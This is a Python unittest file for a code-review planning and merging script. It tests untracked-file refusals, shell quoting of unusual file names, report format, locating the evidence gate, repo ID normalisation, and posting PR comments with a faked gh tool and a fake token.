        with self.assertRaises(sr.Failure):
            sr.merge(self.run_dir, GATE)


class UntrackedTest(PlanBase):
    DONE = '```json\n{"status": "DONE", "notes": "", "findings": []}\n```\n'

    def cli_plan(self, repo, *flags, cwd=None):
        return subprocess.run([sys.executable, str(SCRIPT), '--state-dir', str(self.state), 'plan', '--base', 'main',
                               '--no-judge', *flags], cwd=cwd or repo.root, capture_output=True, text=True,
                              errors='surrogateescape')

    def refusal(self, repo, **flags):
        with self.assertRaises(sr.Failure) as caught:
            self.plan(repo, no_judge=True, **flags)
        return str(caught.exception)

    def run_printed_command(self, message):
        command = message.split('Add them to the review:\n  ', 1)[1].split('\nOr plan', 1)[0]
        subprocess.run(['bash', '-c', command], check=True, capture_output=True)

    def nested(self, repo, path='nest'):
        repo.write({f'{path}/a.py': '1\n'})
        subprocess.run(['git', '-C', str(repo.root / path), 'init', '-q'], check=True)

    def merged(self, repo, *flags):
        result = self.cli_plan(repo, *flags)
        self.assertEqual(result.returncode, 0, result.stderr)
        planned = json.loads(result.stdout)
        run = Path(planned['run'])
        for lane in planned['lanes']:
            if lane['runs'] and lane.get('agent', '') is not None:
                (run / f'{lane["lane"]}.txt').write_text(self.DONE)
        out = sr.merge(run, GATE)
        return json.loads(Path(out['json']).read_text()), Path(out['md']).read_text()

    def test_a_new_code_file_stops_the_plan(self):
        repo = Repo()
        repo.write({'new_code.py': 'def f():\n    pass\n'})
        result = self.cli_plan(repo)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn('new_code.py', result.stderr)
        self.assertIn('--literal-pathspecs add -N -- new_code.py', result.stderr)
        self.assertEqual(list(self.state.rglob('plan.json')), [])

    def test_the_printed_command_adds_each_name(self):
        repo = Repo()
        names = ['a b.py', 'new\nline.py', '*.py', ':(top).py', "it's.py"]
        repo.write({name: 'x = 1\n' for name in names})
        self.run_printed_command(self.refusal(repo))
        self.assertEqual(sorted(path for path, _, _ in self.files(self.plan(repo, no_judge=True))), sorted(names))

    def test_a_name_that_is_not_utf_8_is_quoted_byte_for_byte(self):
        name = os.fsdecode(b'bad\xff \'\\.py')
        out = subprocess.run(['bash', '-c', f'printf %s {sr.shown(name)}'], check=True, capture_output=True).stdout
        self.assertEqual(out, os.fsencode(name))

    def test_the_printed_command_adds_a_name_that_is_not_utf_8(self):
        repo = Repo()
        try:
            (repo.root / os.fsdecode(b'bad\xff.py')).write_text('x = 1\n')
        except OSError:
            self.skipTest('the file system refuses a name that is not UTF-8')
        self.run_printed_command(self.refusal(repo))
        self.assertEqual([status for _, status, _ in self.files(self.plan(repo, no_judge=True))], ['A'])

    def test_the_command_works_with_a_space_in_the_repository_path(self):
        repo = Repo()
        moved = repo.root.parent / f'{repo.root.name} with space'
        repo.root.rename(moved)
        repo.root = moved
        repo.write({'new.py': 'x = 1\n'})
        self.run_printed_command(self.refusal(repo))
        self.assertEqual(self.files(self.plan(repo, no_judge=True)), [('new.py', 'A', None)])

    def test_an_untracked_directory_names_each_file(self):
        repo = Repo()
        repo.write({'pkg/one.py': '1\n', 'pkg/two.py': '2\n'})
        message = self.refusal(repo)
        self.assertIn('pkg/one.py', message)
        self.assertIn('pkg/two.py', message)

    def test_a_nested_repository_is_named_apart(self):
        repo = Repo()
        self.nested(repo)
        repo.write({'new.py': '1\n'})
        message = self.refusal(repo)
        self.assertIn('nested repositor', message)
        self.assertIn('  nest/', message)
        self.assertIn('add -N -- new.py\n', message)

    def test_only_a_nested_repository_prints_no_command(self):
        repo = Repo()
        self.nested(repo)
        self.assertNotIn('add -N', self.refusal(repo))

    def test_a_directory_that_git_cannot_open_stops_the_plan(self):
        repo = Repo()
        repo.write({'locked/a.py': '1\n'})
        locked = repo.root / 'locked'
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        if os.access(locked, os.R_OK):
            self.skipTest('this user reads a directory with mode 000')
        self.assertIn('could not open directory', self.refusal(repo))
        self.assertIn('could not open directory', self.refusal(repo, without_untracked=True))

    def test_an_ignored_file_does_not_stop_the_plan(self):
        repo = Repo({'.gitignore': 'scratch.txt\n'})
        repo.write({'scratch.txt': 'private\n'})
        self.assertEqual(self.files(self.plan(repo, no_judge=True)), [])

    def test_a_file_added_with_intent_is_reviewed(self):
        repo = Repo()
        repo.write({'new.py': 'x = 1\n'})
        repo.git('add', '-N', 'new.py')
        self.assertEqual(self.files(self.plan(repo, no_judge=True)), [('new.py', 'A', None)])

    def test_a_run_from_a_subdirectory_sees_the_whole_worktree(self):
        repo = Repo({'sub/keep.txt': 'k\n'})
        repo.write({'outside.py': '1\n'})
        result = self.cli_plan(repo, cwd=repo.root / 'sub')
        self.assertNotEqual(result.returncode, 0)
        self.assertIn('outside.py', result.stderr)

    def test_a_file_that_appears_during_the_plan_stops_it(self):
        repo = Repo()
        lint = sr.lint_report

        def write_then_lint(root, base):
            repo.write({'late.py': '1\n'})
            return lint(root, base)

        with mock.patch.object(sr, 'lint_report', write_then_lint):
            self.assertIn('changed during the plan', self.refusal(repo))

    def test_only_untracked_files_are_named_as_not_reviewed(self):
        repo = Repo()
        repo.write({'new_code.py': 'x = 1\n'})
        report, markdown = self.merged(repo, '--without-untracked')
        self.assertEqual({lane['status'] for lane in report['lanes']}, {'DONE'})
        self.assertEqual((report['status'], report['not_reviewed']), ('DONE_WITH_CONCERNS', ['new_code.py']))
        self.assertIn('## Not reviewed', markdown)
        self.assertIn('    new_code.py\n', markdown)

    def test_with_no_untracked_file_the_report_has_no_new_part(self):
        report, markdown = self.merged(Repo(), '--without-untracked')
        self.assertEqual(report['status'], 'DONE')
        self.assertNotIn('not_reviewed', report)
        self.assertNotIn('Not reviewed', markdown)

    def test_a_name_that_is_not_one_line_of_text_reaches_the_report(self):
        repo = Repo()
        names = ['new\nline.py']
        repo.write({names[0]: '1\n'})
        try:
            (repo.root / os.fsdecode(b'bad\xff.py')).write_text('1\n')
            names.append(os.fsdecode(b'bad\xff.py'))
        except OSError:
            pass
        report, markdown = self.merged(repo, '--without-untracked')
        self.assertEqual(sorted(report['not_reviewed']), sorted(sr.shown(name) for name in names))
        for name in report['not_reviewed']:
            self.assertIn(f'    {name}\n', markdown)

    def test_the_second_reader_says_that_it_reads_commits_only(self):
        def staged(repo):
            repo.write({'new.py': '1\n'})
            repo.git('add', 'new.py')

        def edited(repo):
            repo.write({'README.md': 'edited\n'})

        def untracked(repo):
            repo.write({'new.py': '1\n'})

        for name, change in (('staged', staged), ('edited', edited), ('untracked', untracked)):
            with self.subTest(name):
                repo = Repo()
                change(repo)
                result = self.plan(repo, no_judge=True, second_reader=True, without_untracked=True)
                self.assertIn('reads commits only', self.lane(result, 'second-reader')['reason'])
        result = self.plan(Repo(), no_judge=True, second_reader=True)
        self.assertNotIn('commits only', self.lane(result, 'second-reader')['reason'])


class ReportFormatTest(PlanBase):
    """merge writes the keys and the value types of the fixture report, which a reader in another repository holds too."""

    start, merge, VALID = MergeTest.start, MergeTest.merge, MergeTest.VALID

    def test_merge_writes_the_keys_and_the_value_types_of_the_fixture_report(self):
        self.start(lanes=self.VALID)
        (self.run_dir / 'tokens.json').write_text(json.dumps(dict.fromkeys(sr.LANES, 1000)))
        written = self.merge()[1]
        fixture = json.loads((ROOT / 'tests/fixtures/self-merge/report.json').read_text())
        kinds = lambda report: {key: type(value).__name__ for key, value in report.items()}
        self.assertEqual(kinds(written), kinds(fixture))
        self.assertLessEqual({'repo', 'branch', 'head', 'status', 'findings'}, set(written))
        self.assertIn(written['status'], sr.STATUS_ORDER)
        self.assertEqual(sr.SEVERITY_ORDER[0], 'blocker')
        self.assertTrue(written['findings'])
        lanes = {lane['lane']: kinds(lane) for lane in fixture['lanes']}
        self.assertTrue(written['lanes'])
        for lane in written['lanes']:
            self.assertEqual(kinds(lane), lanes[lane['lane']])
        known = set().union(*map(set, fixture['findings']))
        types = {key: type(value).__name__ for finding in fixture['findings'] for key, value in finding.items()
                 if value is not None}
        for finding in written['findings']:
            self.assertIn(finding['severity'], sr.SEVERITY_ORDER)
            self.assertLessEqual(set(finding), known)
            self.assertEqual({key: kind for key, kind in kinds(finding).items() if finding[key] is not None},
                             {key: types[key] for key in finding if finding[key] is not None})


class GateFromThePluginTest(PlanBase):
    """merge finds the evidence gate from the place of suite_review.py, never from the home directory."""

    def test_merge_runs_the_gate_of_its_own_plugin_copy(self):
        copy = scratch() / 'plugin'
        shutil.copytree(ROOT / 'plugins/sb-agent-skills', copy)
        marker = scratch() / 'ran'
        (copy / 'skills/evidence-contract/scripts/evidence_gate.py').write_text(
            'import json, os, sys\n'
            "open(os.environ['STUB_MARKER'], 'a').write('ran\\n')\n"
            "print(json.dumps({'ok': False, 'defects': ['the stub gate ran'], 'report': None}))\n")
        repo = Repo({'mod.py': 'x = 1\n'})
        repo.commit({'mod.py': 'x = 2\n'})
        home = scratch()
        env = {**os.environ, **GIT_ENV, 'HOME': str(home), 'STUB_MARKER': str(marker)}
        script = copy / 'skills/suite-review/scripts/suite_review.py'
        planned = subprocess.run([sys.executable, str(script), '--state-dir', str(self.state), 'plan', '--base', 'main',
                                  '--no-judge'], cwd=repo.root, capture_output=True, text=True, env=env)
        self.assertEqual(planned.returncode, 0, planned.stderr)
        run = Path(json.loads(planned.stdout)['run'])
        shutil.copy(FIXTURES / 'lint-valid.txt', run / 'lint.txt')
        merged = subprocess.run([sys.executable, str(script), '--state-dir', str(self.state), 'merge', str(run)],
                                cwd=repo.root, capture_output=True, text=True, env=env)
        self.assertEqual(merged.returncode, 0, merged.stderr)
        self.assertTrue(marker.read_text().startswith('ran'))
        self.assertIn('the stub gate ran', Path(json.loads(merged.stdout)['json']).read_text())
        self.assertEqual(list(home.iterdir()), [])


class JudgeReferenceTest(unittest.TestCase):
    """The reference file of the judge states the command and the fields that ask_judge uses."""

    def test_the_reference_names_what_the_script_sends_and_reads(self):
        text = (ROOT / 'plugins/sb-agent-skills/skills/suite-review/references/judge.md').read_text()
        for word in (sr.JUDGE_VARIABLE, 'noul', 'choice', '--state-file', '--question', '--label', '`probability`',
                     '`probabilities`', '`cost_usd`', '_UNAVAILABLE (<reason>)', 'working directory'):
            with self.subTest(word=word):
                self.assertIn(word, text)


class RepoIdTest(unittest.TestCase):
    """The repo_id copies must agree, because they name the same engram scope and state dirs."""

    CASES = {
        'git@github.com:o/r.git': 'github.com/o/r',
        'https://git@github.com/o/r.git': 'github.com/o/r',
        'ssh://git@github.com:22/o/r.git': 'github.com/o/r',
        'https://github.com:443/o/r': 'github.com/o/r',
        'ssh://git@github.com/o/r.git': 'github.com/o/r',
    }

    def load(self, path, name):
        module_spec = importlib.util.spec_from_file_location(name, ROOT / path)
        module = importlib.util.module_from_spec(module_spec)
        module_spec.loader.exec_module(module)
        return module

    def test_every_copy_agrees(self):
        copies = [sr, self.load('plugins/sb-agent-skills/skills/pickup/scripts/resume_line.py', 'resume_line_copy'),
                  self.load('plugins/sb-agent-skills/skills/second-opinion/scripts/second_reader.py', 'second_reader_copy')]
        for url, expected in self.CASES.items():
            self.assertEqual({copy.repo_id(url) for copy in copies}, {expected}, url)
        self.assertEqual(len({copy.repo_id('/srv/git/r.git') for copy in copies}), 1)


class PostTest(unittest.TestCase):
    TOKEN = 'gho_fake_agent_token_value'

    def setUp(self):
        self.tmp = scratch()
        self.log = self.tmp / 'gh.jsonl'
        self.report = self.tmp / 'report.md'
        self.report.write_text('# Suite review\n')

    def post(self, *extra, token=TOKEN, mode='', **more):
        env = {**os.environ, 'PATH': f'{FIXTURES / "bin"}:{os.environ["PATH"]}', 'FAKE_LOG': str(self.log),
               'FAKE_TOKEN': token, 'FAKE_GH_MODE': mode, sr.ACCOUNT_VARIABLE: 'example-agent', **more}
        env.pop('GH_TOKEN', None)
        for name in [name for name, value in more.items() if value is None]:
            del env[name]
        result = subprocess.run([sys.executable, str(SCRIPT), 'post', str(self.report), '--pr', '7', *extra],
                                capture_output=True, text=True, env=env)
        calls = [json.loads(line) for line in self.log.read_text().splitlines()] if self.log.exists() else []
        return result, calls

    def test_posts_as_the_agent_account_without_exposing_the_token(self):
        result, calls = self.post()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(calls[0]['argv'], ['auth', 'token', '--user', 'example-agent'])
        self.assertEqual(calls[1]['argv'], ['pr', 'comment', '7', '--body-file', str(self.report)])
        self.assertTrue(calls[1]['agent_token'])
        self.assertNotIn(self.TOKEN, json.dumps([c['argv'] for c in calls]))
        self.assertNotIn(self.TOKEN, result.stdout + result.stderr)

    def test_no_agent_account_posts_nothing_exits_4_and_names_as_active(self):
        result, calls = self.post(**{sr.ACCOUNT_VARIABLE: None})
        self.assertEqual((result.returncode, calls), (4, []))
        self.assertIn(sr.ACCOUNT_VARIABLE, result.stderr)
        self.assertIn('--as-active', result.stderr)

    def test_404_exits_4(self):
        result, _ = self.post(mode='404')
        self.assertEqual(result.returncode, 4)
        self.assertIn('404', result.stderr)
        self.assertNotIn(self.TOKEN, result.stdout + result.stderr)

    def test_missing_token_exits_4_with_the_reason(self):
        result, calls = self.post(token='')
        self.assertEqual(result.returncode, 4)
        self.assertIn('no oauth token found', result.stderr)
        self.assertNotIn(['pr', 'comment'], [c['argv'][:2] for c in calls])

    def test_a_missing_pull_request_is_not_blamed_on_the_account(self):
        result, calls = self.post(mode='no-pr')
        self.assertEqual(result.returncode, 2)
        self.assertIn('not found with the active account either', result.stderr)
        self.assertIn('logged in to github.com', result.stderr)

    def test_as_active_skips_the_agent_token(self):
        result, calls = self.post('--as-active', mode='404')
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual([c['argv'][:2] for c in calls], [['pr', 'comment']])
        self.assertFalse(calls[0]['agent_token'])


if __name__ == '__main__':
    unittest.main()
